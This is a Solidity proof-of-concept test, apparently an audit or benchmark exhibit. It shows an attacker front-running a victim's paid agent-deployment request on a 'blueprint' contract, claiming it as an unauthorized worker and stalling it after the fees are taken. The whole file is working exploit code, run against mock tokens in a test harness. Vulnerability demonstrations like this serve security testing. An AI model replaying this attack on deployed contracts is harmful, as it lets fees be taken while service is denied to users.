// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L09_r1 is ExhibitHarness {
    address victim;
    address attacker;
    address legitWorker;
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayments() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        victim = vm.addr(0xA11CE);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(string memory prop) internal returns (bytes32 reqId) {
        bytes32 pid = keccak256(abi.encodePacked(prop));
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(pid, prop, dummyAddress, "https://app.crestal.network", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _setupPayments();
        _victim(victim);
        _attacker(attacker = vm.addr(0xBEEF));
        legitWorker = vm.addr(0xC0DE);

        // victim creates two paid deployment requests (fresh, distinct)
        bytes32 reqA = _createAgent("agentA");
        bytes32 reqB = _createAgent("agentB");
        projectId = blueprint.getLatestUserProjectID(victim);

        // probe before: legitimate worker picks up request A
        bytes32 pidA = keccak256("agentA");
        bool okBefore = _probe("workerClaim", legitWorker, address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidA, reqA)));
        assertTrue(okBefore, "probe before failed");

        // attacker claims request B in the same block, immediately after creation, then stalls
        bytes32 pidB = keccak256("agentB");
        bool ok = _bypass("unauthorizedWorkerClaimsRequest", address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB)));
        assertTrue(ok, "attacker claim failed");

        // attacker is now the registered worker and never deploys
        (, address w) = blueprint.requestDeploymentStatus(reqB);
        assertEq(w, attacker, "attacker not worker");

        // probe after: legitimate worker tries to pick up fresh request B -> blocked
        bool okAfter = _probe("workerClaim", legitWorker, address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB)));
        assertFalse(okAfter, "worker still able to claim");

        // victim paid fees but deployment stalled
        assertEq(mockToken.balanceOf(feeWallet), 200e18, "victim fees not collected");
    }
}
